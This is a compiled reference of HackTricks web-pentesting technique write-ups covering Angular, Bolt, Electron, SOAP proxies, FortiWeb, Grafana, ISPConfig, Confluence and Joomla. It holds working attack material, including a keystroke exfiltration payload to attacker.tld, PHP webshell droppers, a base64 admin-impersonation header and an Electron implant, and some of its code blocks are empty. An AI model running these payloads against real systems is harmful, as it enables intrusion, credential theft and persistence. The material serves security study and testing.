# Web (General) — Techniques

165 step-by-step write-ups.

## Angular security model

**Target:** N/A (reference: HACKTRICKS)

Angular's design includes encoding or sanitization of all data by default, making it increasingly difficult to discover and exploit XSS vulnerabilities in Angular projects. There are two distinct scenarios for data handling:

1.  Interpolation or ``- performs context-sensitive encoding and interprets user input as text;

    ```jsx
    //app.component.ts
    test = "<script>alert(1)</script><h1>test</h1>";

    //app.component.html
    
    ```

    Result: `&lt;script&gt;alert(1)&lt;/script&gt;&lt;h1&gt;test&lt;/h1&gt;`
2.  Binding to properties, attributes, classes and styles or `[attribute]="user_input"` - performs sanitization based on the provided security context.

    ```jsx
    //app.component.ts
    test = "<script>alert(1)</script><h1>test</h1>";

    //app.component.html
    
    ```

    Result: `<h1>test</h1>`

There are 6 types of `SecurityContext` :

* `None`;
* `HTML` is used, when interpreting value as HTML;
* `STYLE` is used, when binding CSS into the `style` property;
* `URL` is used for URL properties, such as `<a href>`;
* `SCRIPT` is used for JavaScript code;
* `RESOURCE_URL` as a URL that is loaded and executed as code, for example, in `<script src>`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bypass Security Trust methods

**Target:** N/A (reference: HACKTRICKS)

Angular provides methods that bypass its default sanitization and mark a value as trusted in a specific context, as shown in the following five examples:

1.  `bypassSecurityTrustUrl` marks the given value as a trusted URL:

```jsx
    //app.component.ts
    this.trustedUrl = this.sanitizer.bypassSecurityTrustUrl('javascript:alert()');

//app.component.html
    <a class="e2e-trusted-url" [href]="trustedUrl">Click me</a>

//result
    <a _ngcontent-pqg-c12="" class="e2e-trusted-url" href="javascript:alert()">Click me</a>
    ```
2.  `bypassSecurityTrustResourceUrl` is used to indicate the given value is a safe resource URL:

```jsx
    //app.component.ts
    this.trustedResourceUrl = this.sanitizer.bypassSecurityTrustResourceUrl("https://www.google.com/images/branding/googlelogo/1x/googlelogo_light_color_272x92dp.png");

//app.component.html
    <iframe [src]="trustedResourceUrl"></iframe>

//result
    <iframe _ngcontent-nre-c12="" src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_light_color_272x92dp.png"></iframe>
    ```
3.  `bypassSecurityTrustHtml` is used to indicate the given value is safe HTML. Note that inserting `script` elements into the DOM tree in this way will not cause them to execute the enclosed JavaScript code, because of how these elements are added to the DOM tree.

```jsx
    //app.component.ts
    this.trustedHtml = this.sanitizer.bypassSecurityTrustHtml("<h1>html tag</h1><svg onclick=\"alert('bypassSecurityTrustHtml')\" style=display:block>blah</svg>");

//app.component.html
    

//result
    <h1>html tag</h1>
    <svg onclick="alert('bypassSecurityTrustHtml')" style="display:block">blah</svg>
    ```
4.  `bypassSecurityTrustScript` marks the given value as trusted JavaScript. It does not make a `<script>` element inserted through `innerHTML` execute; browser DOM insertion semantics still apply.

```jsx
    //app.component.ts
    this.trustedScript = this.sanitizer.bypassSecurityTrustScript("alert('bypass Security TrustScript')");

//app.component.html
    <script [innerHtml]="trustedScript"></script>

//result
    -
    ```
5.  `bypassSecurityTrustStyle` is used to indicate the given value is safe CSS. The following example illustrates CSS injection:

```jsx
    //app.component.ts
    this.trustedStyle = this.sanitizer.bypassSecurityTrustStyle('background-image: url(https://example.com/exfil/a)');

//app.component.html
    <input type="password" name="pwd" value="01234" [style]="trustedStyle">

//result
    Request URL: GET example.com/exfil/a
    ```

Angular provides a `sanitize` method to sanitize data before displaying it in views. This method employs the security context provided and cleanses the input accordingly. It is, however, crucial to use the correct security context for the specific data and context. For instance, applying a sanitizer with `SecurityContext.URL` on HTML content does not provide protection against dangerous HTML values. In such scenarios, misuse of security context could lead to XSS vulnerabilities.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Code execution through template editing

**Target:** N/A (reference: HACKTRICKS)

An administrator who can edit the active theme may be able to obtain code execution by inserting a dangerous Twig expression into a rendered template. This depends on the Bolt/Twig version and on which functions or filters the installation exposes; verify the configuration rather than assuming that the example payload is supported. Bolt themes consist of Twig templates, with `index.twig` normally serving as the home-page template.

1. Sign in to the Bolt back end, normally at `/bolt`.
2. Select **Configuration** → **View Configuration** → **Main Configuration**, or browse to `/bolt/file-edit/config?file=/bolt/config.yaml` where that legacy editor route is enabled.
3. Record the configured theme name.

<figure><img src="../../images/image (771).png" alt="Bolt CMS configuration editor showing the active theme"><figcaption>Identifying the active Bolt theme.</figcaption></figure>]](#references)</sup>

<figure><img src="../../images/image (771).png" alt="Bolt CMS configuration editor showing the active theme"><figcaption>Identifying the active Bolt theme.</figcaption></figure>

4. Open **File management** → **View & edit templates**, select the active theme (for example, `base-2021`), and edit a template that will be rendered, such as `index.twig`. On affected versions, the route may resemble `/bolt/file-edit/themes?file=/base-2021/index.twig`.
5. Insert an authorized [Twig server-side template injection test](../../pentesting-web/ssti-server-side-template-injection/index.html#twig-php) and save the template. For example, if the PHP `system` callback is exposed through Twig's `filter` filter, the following expression attempts a reverse shell:

```twig
   
   ```

<figure><img src="../../images/image (948).png" alt="Bolt CMS theme editor with a Twig template selected"><figcaption>Editing a template in the active theme.</figcaption></figure>

6. Select **Maintenance** → **Clear the cache**, then request the modified page. Bolt notes that configuration or template-related changes may require a cache clear before they become visible.

> [!WARNING]
> Template editing changes application files and can affect every visitor. Back up the original template, use a benign proof first, and restore the file immediately after testing.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `ROLE_EDITOR` async-upload to template execution (Bolt 6.1.6 and earlier)

**Target:** N/A (reference: HACKTRICKS)

Bolt 6.1.6 and earlier allowed an authenticated user with `ROLE_EDITOR` to upload a `.twig` file into the active theme through the asynchronous upload controller and then select that file in an editable record's `templateselect` field. Rendering the record evaluates the attacker-controlled Twig with the web-server user's privileges. Bolt 6.1.7 fixed the chain by enforcing the location-specific `managefiles:<location>` permission; it is distinct from the administrator-only template editor technique above.

The chain requires all of the following.

- Valid editor credentials with the generic `upload` permission.
- `twig` in `accept_file_types` and a writable active-theme directory.
- An editable ContentType containing a `templateselect` field.
- The active theme name and, when configured, its `template_directory`.

The following workflow verifies the chain with an inert payload.

1. From a normal file/image upload widget available to the editor, capture the session cookie and the `_csrf_token` generated for `upload`.
2. Create an inert template first, for example `poc.twig` containing `BOLT-TWIG-`.
3. Replay the multipart upload while changing the destination to the theme location. The backend prefix defaults to `/bolt` but is configurable:

```bash
   curl -sS -b cookies.txt \
     -F "_csrf_token=$TOKEN" \
     -F "file=@poc.twig;type=text/plain" \
     'https://target.example/bolt/async/upload?location=themes&path=base-2021'
   ```

4. Edit a permitted record, choose `poc.twig` in its template-select field, save it, and request or preview the public record. A response containing `BOLT-TWIG-49` proves controlled template evaluation; only then use an authorized payload from the [Twig SSTI page](../../pentesting-web/ssti-server-side-template-injection/index.html#twig-php).
5. Restore the record's original template selection and remove the uploaded file.

The vulnerable controller validates the upload CSRF token, constrains `path` to the selected location, and applies the configured extension/size rules, but it did not authorize the caller for the requested `location`. Therefore, an invalid-token or disallowed-extension response does **not** establish that the authorization flaw is fixed. Retest with a valid token and inert allowed file: Bolt 6.1.7 or a backport should reject an editor that lacks `managefiles:themes` before writing to the theme.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Validated input reused later in `system()` / shell-outs

**Target:** N/A (reference: HACKTRICKS)

A frequent review failure is validating input with a parser and later reusing the **original raw string** in a shell command:

```c
if (!inet_aton(ip_addr, &parsed)) {
    return 1;
}

snprintf(cmd, sizeof(cmd), "ping '%s'", ip_addr);
system(cmd);
```

Parsing the data does **not** make the original string safe. If execution reaches `system()`, `popen()`, `execl("/bin/sh", ...)`, or similar shell-backed helpers, metacharacters in the original input can still become **command injection / RCE**.

During review, check for this sequence:

1. Input is parsed or normalized into a structured object.
2. A security decision is made using the parsed form.
3. The original string is later passed to a shell.

Safer patterns:

- avoid the shell entirely
- use `execve()`/`posix_spawn()` with a fixed argv array
- derive the executed argument from the validated canonical form instead of the original input
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Agentic SAST pipelines

**Target:** N/A (reference: HACKTRICKS)

Modern **AI-assisted code review** works better as a **staged pipeline** than as a single `scan this repo` prompt. A practical pattern used by tools such as **[Visa Vulnerability Agentic Harness (VVAH)](https://github.com/visa/visa-vulnerability-agentic-harness)** is:

Large defensive initiatives such as Project Glasswing also illustrate the growing use of frontier models for vulnerability discovery, but model output still needs evidence-based human validation before remediation.

1. **Threat-model first**: inventory entrypoints, assets, trust boundaries, API boundaries, authz paths, taint candidates and reachable components before deep review. If available, enrich this with CMDB / known-CVE / control data so the model prioritizes realistic attack paths instead of isolated code smells.
2. **Split research by lens**: run separate passes for access control, business logic, crypto, deserialization, IaC, batch/ETL, or language-specific sinks instead of trusting one generic review.
3. **Require deterministic gates**: only promote a finding if it survives policy checks such as evidence completeness, majority voting, or repeated independent review.
4. **Add adversarial verification**: force a second pass that tries to prove the trust-boundary crossing and exploitability: attacker-controlled input, source-to-sink reachability, missing authorization, privilege boundary crossed, and realistic impact.
5. **Report chains, not only single bugs**: deduplicate related findings, map them to **CWE/CVSS**, and emit **SARIF** so the output can be ingested by code-scanning and vuln-management platforms.

This usually produces fewer but **higher-signal triage candidates** and is especially useful in large repos where the bottleneck is analyst triage time rather than raw finding count.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Subverting file-transfer RPCs

**Target:** N/A (reference: HACKTRICKS)

Multiplayer save synchronization used a two-packet handshake:

1. `OnSendFileInit` — carries the UTF‑16 filename the client should use when saving the incoming payload.
2. `OnSendFileData` — streams raw file contents in fixed-size chunks.

Because the server serializes the filename through `ByteStreamWriteString()` right before sending, a Frida hook can swap the pointer to a traversal payload while keeping packet sizes intact.

Filename swapper

```javascript
const writeStr = ptr('0x1003A250');
const ByteStreamWriteString = new NativeFunction(writeStr, 'pointer', ['pointer', 'pointer']);
const evil = Memory.allocUtf16String('..\\..\\..\\..\\Sauvegarde.sww');

Interceptor.attach(writeStr, {
  onEnter(args) {
    const src = args[1].readPointer();
    const value = src.readUtf16String();
    if (value && value.indexOf('Sauvegarde.sww') !== -1) {
      args[1].writePointer(evil);
    }
  }
});
```

Victim clients performed zero sanitisation and wrote the received save to whatever path the hostile host supplied, e.g. dropping into `C:\User\user` instead of the intended `...\Savegames\MPShare` tree. On Windows installations of Anno 1404 the game directory is world-writable, so the traversal instantly becomes an arbitrary file write primitive:

- **Drop DLLs** for classic search-order hijacking on next launch, or
- **Overwrite asset archives** (RDA files) so that weaponized models, textures, or scripts are loaded live during the same session.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Turning path traversal into live asset execution

**Target:** N/A (reference: HACKTRICKS)

Once you can upload arbitrary bytes, replace any frequently loaded asset:

1. **Unpack the archive.** RDA archives are DEFLATE-based containers whose metadata is optionally XOR-obfuscated with `srand(0xA2C2A)` seeded streams. Tools like [RDAExplorer](https://github.com/lysanntranvouez/RDAExplorer) re-pack archives after edits.
2. **Inject a malicious `.gr2`.** The trojanized Granny 3D file carries the relocation exploit that overwrites `SectionContentArray` and, through a two-stage relocation sequence, gains an arbitrary 4-byte write inside `granny2.dll`.
3. **Hijack allocator callbacks.** With ASLR disabled and DEP off, replacing the `malloc/free` function pointers in `granny2.dll` redirects the next allocation to your shellcode, giving immediate RCE without waiting for the victim to restart the game.

This pattern generalises to any title that streams structured assets from binary archives: combine RPC-level traversal for delivery and unsafe relocation processing for code execution.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Detection

**Target:** N/A (reference: HACKTRICKS)

1. Look for dynamic calls to `Template()` / `Engine.from_string()` / `render_to_string()` that include *any* unsanitised request data.
2. Send a time-based or arithmetic payload:
   ```django
   
   ```
   If the rendered output contains `49` the input is compiled by the template engine.
3. DTL is **not Jinja2**: arithmetic/loop payloads regularly raise `TemplateSyntaxError`/500 while still proving evaluation. Polyglots like `$%` are good crash-or-render probes.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Primitive 1 – NTLM capture / relay via UNC targets

**Target:** N/A (reference: HACKTRICKS)

1. Gain control over `SoapHttpClientProtocol.Url` (direct setter, config value, database row, etc.).
2. Point it to a UNC path like `file://attacker.local/sink/payload`.
3. The CLR opens the path via SMB and performs integrated authentication, leaking NTLM challenge/response to the attacker.
4. Use captured hashes for offline cracking or NTLM relay (SMB/HTTP) if signing/EPA are absent.

This applies to **any** .NET SOAP/HTTP proxy path that accepts user input, even if no further exploitation is possible.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Primitive 2 – Arbitrary file writes via `file://`

**Target:** N/A (reference: HACKTRICKS)

1. Set `Url = "file:///inetpub/wwwroot/poc.aspx"` (or any writable path) before the proxy call.
2. Invoke any SOAP method; the framework writes the entire SOAP envelope to the chosen path, overwriting existing files.
3. User-controlled arguments appear inside XML elements, letting attackers drop CSHTML/ASPX payloads or poison config files.

Limitations:

- Content is always XML; scalar fields are entity-encoded, so injecting `<script>` via plain strings requires additional tricks.
- Meaningful payloads need at least one attacker-influenced argument or the ability to modify the method signature (see WSDL abuse).

Runtime often throws `Client found response content type of 'application/octet-stream', but expected 'text/xml'` after the write—treat this error as an IOC.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Typical attack workflow

**Target:** N/A (reference: HACKTRICKS)

1. Identify functionality that accepts a WSDL URL or otherwise lets users configure SOAP endpoints (e.g., Barracuda `InvokeRemoteMethod`, Ivanti EPM connectors, Umbraco 8 Forms datasources, PowerShell `New-WebServiceProxy`).
2. Host a malicious WSDL whose `soap:address` points to a writable path or UNC share and whose schema definitions provide payload-friendly methods/types.
3. Trigger the import/compilation. The target emits a proxy DLL with attacker-controlled constructor and methods.
4. When the application invokes the generated method, the SOAP request is serialized and written to the attacker-specified path, embedding the payload.
5. Execute the dropped file (browse to `poc.aspx?cmd=whoami`, load the CSHTML, or let PowerShell run the script) or replay captured NTLM material.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Auto-generated proxies via `ServiceDescriptionImporter`

**Target:** N/A (reference: HACKTRICKS)

Many products expose "custom web service" features that accept a WSDL URL, then:

1. `ServiceDescription.Read()` the attacker-controlled WSDL.
2. `ServiceDescriptionImporter` generates C# proxy classes extending `SoapHttpClientProtocol`.
3. CodeDOM compiles the proxy and reflection calls the requested method.

The attacker fully controls:

- `soap:address` / `soap12:address` `location` → becomes `base.Url` (can set `file://` or UNC paths).
- Method names, parameter lists, complex types and serializers.
- Namespace URIs that end up as `xmlns:*` attributes in every SOAP message.

No scheme validation occurs, so every generated proxy inherits the original design flaw.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Via ASPX webshell upload

**Target:** N/A (reference: HACKTRICKS)

1. Go to **`Settings → Security → More → More Security Settings`**.
2. Append `aspx` (or `asp`) to **Allowable File Extensions** and **Save**.
3. Browse to **`/admin/file-management`** and upload `shell.aspx`.
4. Trigger it at **`/Portals/0/shell.aspx`**.

Before **9.13.2**, DNN mostly validated uploads by **extension** and not by actual file contents. That means renamed PE files (for example a file beginning with `MZ` but named `payload.jpg`) could still be staged in the portal file store. By itself this is not IIS RCE, but it is a useful primitive for later overwrite / execution chains.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Username enumeration

**Target:** N/A (reference: HACKTRICKS)

Drupal installs define the following broad roles by default; permissions and any additional roles are site-configurable:

1. **`Administrator`**: This user has complete control over the Drupal website.
2. **`Authenticated User`**: These users can log in to the website and perform operations such as adding and editing articles based on their permissions.
3. **`Anonymous`**: All website visitors are designated as anonymous. By default, these users are only allowed to read posts.

**To enumerate users you can:**

- **Profile probing:** Request `/user/1`, `/user/2`, `/user/3` and compare status, body, redirects, and timing. This only enumerates users when the site exposes distinguishable responses.
- **Registry**: Access`/user/register` and try to create a username and if the name is already taken it will be indicated in an error from the server.
- **Reset password**: Try to reset the password of a user and if the user doesn't exist it will be indicated clearly in an error message.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Local backdooring via V8 heap snapshot tampering (Electron/Chromium) – CVE-2025-55305

**Target:** N/A (reference: HACKTRICKS)

Electron and Chromium-based apps deserialize a prebuilt V8 heap snapshot at startup (v8_context_snapshot.bin, and optionally browser_v8_context_snapshot.bin) to initialize each V8 isolate (main, preload, renderer). Historically, Electron’s integrity fuses did not treat these snapshots as executable content, so they escaped both fuse-based integrity enforcement and OS code-signing checks. As a result, replacing the snapshot in a user-writable installation provided stealthy, persistent code execution inside the app without modifying the signed binaries or ASAR.

Key points
- Integrity gap: EnableEmbeddedAsarIntegrityValidation and OnlyLoadAppFromAsar validate app JavaScript inside the ASAR, but they did not cover V8 heap snapshots (CVE-2025-55305). Chromium similarly does not integrity-check snapshots.
- Attack preconditions: Local file write into the app’s installation directory. This is common on systems where Electron apps or Chromium browsers are installed under user-writable paths (e.g., %AppData%\Local on Windows; /Applications with caveats on macOS).
- Effect: Reliable execution of attacker JavaScript in any isolate by clobbering a frequently used builtin (a “gadget”), enabling persistence and evasion of code-signing verification.
- Affected surface: Electron apps (even with fuses enabled) and Chromium-based browsers that load snapshots from user-writable locations.

Generating a malicious snapshot without building Chromium
- Use the prebuilt electron/mksnapshot to compile a payload JS into a snapshot and overwrite the application’s v8_context_snapshot.bin.

Example minimal payload (prove execution by forcing a crash)
```js
// Build snapshot from this payload
// npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"
// Replace the application’s v8_context_snapshot.bin with the generated file

const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

Isolate-aware payload routing (run different code in main vs. renderer)
- Main process detection: Node-only globals like process.pid, process.binding(), or process.dlopen are present in the main process isolate.
- Browser/renderer detection: Browser-only globals like alert are available when running in a document context.

Example gadget that probes main-process Node capabilities once
```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

// Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

// Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

Renderer/browser-context data theft PoC (e.g., Slack)
```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

Operator workflow
1) Write payload.js that clobbers a common builtin (e.g., Array.isArray) and optionally branches per isolate.
2) Build the snapshot without Chromium sources:
   - npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"
3) Overwrite the target application’s snapshot file(s):
   - v8_context_snapshot.bin (always used)
   - browser_v8_context_snapshot.bin (if the LoadBrowserProcessSpecificV8Snapshot fuse is used)
4) Launch the application; the gadget executes whenever the chosen builtin is used.

Notes and considerations
- Integrity/signature bypass: Snapshot files are not treated as native executables by code-signing checks and (historically) were not covered by Electron’s fuses or Chromium integrity controls.
- Persistence: Replacing the snapshot in a user-writable install typically survives app restarts and looks like a signed, legitimate app.
- Chromium browsers: The same tampering concept applies to Chrome/derivatives installed in user-writable locations. Chrome has other integrity mitigations but explicitly excludes physically local attacks from its threat model.

Detection and mitigations
- Treat snapshots as executable content and include them in integrity enforcement (CVE-2025-55305 fix).
- Prefer admin-writable-only install locations; baseline and monitor hashes for v8_context_snapshot.bin and browser_v8_context_snapshot.bin.
- Detect early-runtime builtin clobbering and unexpected snapshot changes; alert when deserialized snapshots do not match expected values.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Post-exploitation: ASAR/main-process implants

**Target:** N/A (reference: HACKTRICKS)

If you obtain **write access** to an Electron app resources directory, a very practical post-exploitation primitive is to **patch `app.asar`** (or the JS entrypoint it loads) and wait for the user to relaunch the app. Unlike a renderer-only XSS, code loaded from the **main process** executes in the app's **Node.js runtime**, so it can usually access the **filesystem**, spawn commands, hook Electron APIs, and inspect authenticated application state.

Typical workflow:

1. Extract `app.asar` and identify the real bootstrap file from `package.json` (`main`) or the existing startup logic.
2. Add a small loader in the **main process** (or a preload/main-process hook) and repack the archive.
3. Wait for the application to start again and use the implant to capture runtime data after the user unlocks or authenticates to the desktop app.

Minimal bootstrap patch example:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Practical implications:

- **Trusted-client data theft**: once the desktop app decrypts or loads data for the user, the implant can read it from the runtime. This is why **E2EE messaging clients** (Signal/Slack/Mattermost) and **vault/secret managers** are still interesting targets at the endpoint layer.
- **Session/token abuse**: Electron implants can steal app cookies, bearer tokens, request headers, workspace files, or repo credentials exposed to the running client (for example, authenticated VS Code extensions or Git integrations).
- **Victim-context pivoting**: a patched app can proxy requests through the victim workstation, reusing the victim IP, TLS fingerprint, and application session instead of only exfiltrating raw tokens.

> [!NOTE]
> If the target enables **ASAR integrity** / **OnlyLoadAppFromAsar** or hardened Electron **fuses**, you may need a different local code-loading primitive (for example, fuse abuse or snapshot tampering). See the macOS-specific injection page for more local implant options and fuse details.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## RCE: XSS + contextIsolation

**Target:** N/A (reference: HACKTRICKS)

The _**contextIsolation**_ introduces the **separated contexts between the web page scripts and the JavaScript Electron's internal code** so that the JavaScript execution of each code does not affect each. This is a necessary feature to eliminate the possibility of RCE.

If the contexts aren't isolated an attacker can:

1. Execute **arbitrary JavaScript in renderer** (XSS or navigation to external sites)
2. **Overwrite the built-in method** which is used in preload or Electron internal code to own function
3. **Trigger** the use of **overwritten function**
4. RCE?

There are 2 places where built-int methods can be overwritten: In preload code or in Electron internal code:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## End-to-end abuse pattern (unauthenticated → admin)

**Target:** N/A (reference: HACKTRICKS)

1) Reach `/cgi-bin/fwbcgi` via an API-prefix traversal.
2) Provide any valid JSON body (e.g., `{}`) to satisfy the input check.
3) Send header `CGIINFO: <base64(json)>` where the JSON defines the target identity.
4) POST the backend JSON expected by `fwbcgi` to perform privileged actions (e.g., create an admin user for persistence).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Root cause chain

**Target:** N/A (reference: HACKTRICKS)

1) API-prefix path traversal to internal CGI
- Any request path that begins with a valid FortiWeb API prefix (e.g., `/api/v2.0/cmdb/` or `/api/v2.0/cmd/`) can traverse with `../` to `/cgi-bin/fwbcgi`.

2) Minimal-body validation bypass
- Once `fwbcgi` is reached, a first gate performs a permissive JSON check keyed by a per-path file under `/var/log/inputcheck/`. If the file is absent, the check passes immediately. If present, the body only needs to be valid JSON. Use `{}` as a minimal compliant body.

3) Header-driven user impersonation
- The program reads the CGI environment variable `HTTP_CGIINFO` (derived from the HTTP header `CGIINFO`), Base64-decodes it, parses JSON, and copies attributes directly into the login context, setting the domain/VDOM. Keys of interest:
  - `username`, `loginname`, `vdom`, `profname`
- Example JSON to impersonate the built-in admin:

```json
{
  "username": "admin",
  "profname": "prof_admin",
  "vdom": "root",
  "loginname": "admin"
}
```

Base64 of the above (as used in-the-wild):

```
eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJwcm9mbmFtZSI6ICJwcm9mX2FkbWluIiwgInZkb20iOiAicm9vdCIsICJsb2dpbm5hbWUiOiAiYWRtaW4ifQ==
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Buried bare repositories & repo-detection abuse

**Target:** N/A (reference: HACKTRICKS)

Git discovers repositories by walking upward and looking for `HEAD`, `config`, `objects/`, and `refs/`. Therefore, an attacker can **bury a bare repository inside a normal repository subdirectory** and wait until the service runs Git from there.

1. Create a nested bare repo.
2. Change `bare = true` to `bare = false`.
3. Add `core.worktree` and an execution directive such as `core.fsmonitor`.
4. If the service later `cd`s into that folder and runs `git status` / `git diff`, Git loads the buried config and executes your helper.

Also check whether deleting/corrupting `.git/HEAD` could make Git stop recognizing the intended repository and **fall through** to a planted bare repo in the same or parent directory.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Manual Query Pattern Using DuckDB and shellfs

**Target:** N/A (reference: HACKTRICKS)

- Abuse flow (2 queries):
  1) Install and load the shellfs extension, run a command, redirect combined output to a temp file via pipe
  2) Read back the temp file using `read_blob`

Example SQL Expressions payloads that get passed to DuckDB:
```sql
-- 1) Prepare shellfs and run command
SELECT 1; INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('CMD >/tmp/grafana_cmd_output 2>&1 |');
-- 2) Read the output back
SELECT content FROM read_blob('/tmp/grafana_cmd_output');
```
Replace CMD with your desired command. For file-read (LFI) you can instead use DuckDB file functions to read local files.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Looting datasources and secrets

**Target:** N/A (reference: HACKTRICKS)

Grafana separates browser-readable configuration from encrypted secrets:

- **`jsonData`** is visible to users in the browser and is commonly enough to enumerate internal hosts, tenants, auth modes, header names, AWS regions, Elasticsearch indexes, Loki tenants, Prometheus URLs, and similar recon data.
- **`secureJsonData`** is encrypted server-side and no longer readable from the browser after the datasource is saved.

Post-exploitation workflow:

1. Dump **`grafana.ini`** and recover **`secret_key`**.
2. Loot **`grafana.db`** and provisioning files.
3. Enumerate datasources and plugin configuration to find reusable credentials and internal endpoints.
4. If migrating or replaying the database in another Grafana instance, keep the same **`secret_key`** or stored datasource passwords/tokens will not decrypt correctly.

Why **`secret_key`** matters in newer versions:

- Since Grafana v9, database secrets use envelope encryption.
- Grafana encrypts secrets with **data encryption keys (DEKs)**, and those DEKs are encrypted with a **key encryption key (KEK)** derived from **`secret_key`**.
- From an attacker perspective, **`grafana.db` + `secret_key`** is the pair worth stealing.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Writable webroot → ASPX command shell

**Target:** N/A (reference: HACKTRICKS)

1. Verify ACLs: `icacls C:\inetpub\wwwroot` or `cacls .` looking for `(F)` on your user/group.
2. Upload a command webshell (e.g., fuzzdb/tennc `cmd.aspx`) using PowerShell:
3. Request `/shell.aspx` and run commands; identity typically shows `iis apppool\defaultapppool`.
4. Combine with Potato-family LPE (e.g., GodPotato/SigmaPotato) when the AppPool token has SeImpersonatePrivilege to pivot to SYSTEM.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Manual exploitation flow

**Target:** N/A (reference: HACKTRICKS)

1) Open/create a language file to obtain CSRF tokens

Send a first POST to initialize the form and parse the CSRF fields from the HTML response (`csrf_id`, `csrf_key`). Example request path: `/admin/language_edit.php`.

2) Inject PHP via records[] and save

Submit a second POST including the CSRF fields and a malicious translation record. Minimal command-execution probes:

```http
POST /admin/language_edit.php HTTP/1.1
Host: 127.0.0.1:9001
Content-Type: application/x-www-form-urlencoded
Cookie: ispconfig_auth=...

lang=en&module=admin&file=messages&csrf_id=<id>&csrf_key=<key>&records[]=<?php echo shell_exec('id'); ?>
```

Out-of-band test (observe ICMP):

```http
records[]=<?php echo shell_exec('ping -c 1 10.10.14.6'); ?>
```

3) Write files and drop a webshell

Use `file_put_contents` to create a file under a web-reachable path (e.g., `admin/`):

```http
records[]=<?php file_put_contents('admin/pwn.txt','owned'); ?>
```

Then write a simple webshell using base64 to avoid bad characters in the POST body:

```http
records[]=<?php file_put_contents('admin/shell.php', base64_decode('PD9waHAgc3lzdGVtKCRfUkVRVUVTVFsiY21kIl0pIDsgPz4K')); ?>
```

Use it:

```bash
curl 'http://127.0.0.1:9001/admin/shell.php?cmd=id'
```

If PHP is executed as root (e.g., via `php -S 127.0.0.1:8080` started by root), this yields immediate root RCE. Otherwise, you gain code execution as the web server user.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CVE-2023-22515 – setup reactivation admin creation (auth bypass)

**Target:** N/A (reference: HACKTRICKS)

* Publicly reachable Confluence Data Center/Server 8.0.0–8.5.1 allows flipping `setupComplete` and re‑running `/setup/setupadministrator.action` to create a new admin account.
* Minimal exploit flow:
  1. `GET /server-info.action` (unauthenticated) to ensure reachability.
  2. `POST /server-info.action` with `buildNumber` parameters to toggle setup flag.
  3. `POST /setup/setupadministrator.action` with `fullName`, `email`, `username`, `password`, `confirm` to spawn an admin.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## RCE

**Target:** N/A (reference: HACKTRICKS)

If you managed to get **admin credentials** you can **RCE inside of it** by adding a snippet of **PHP code** to gain **RCE**. We can do this by **customizing** a **template**.

1. **Click** on **`Templates`** on the bottom left under `Configuration` to pull up the templates menu.
2. **Click** on a **template** name. Let's choose **`protostar`** under the `Template` column header. This will bring us to the **`Templates: Customise`** page.
3. Finally, you can click on a page to pull up the **page source**. Let's choose the **`error.php`** page. We'll add a **PHP one-liner to gain code execution** as follows:
   1. **`system($_GET['cmd']);`**
4. **Save & Close**
5. `curl -s http://joomla-site.local/templates/protostar/error.php?cmd=id`
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Practical exploitation workflow

**Target:** N/A (reference: HACKTRICKS)

1. Capture a legitimate upload and replay it in Burp Repeater.
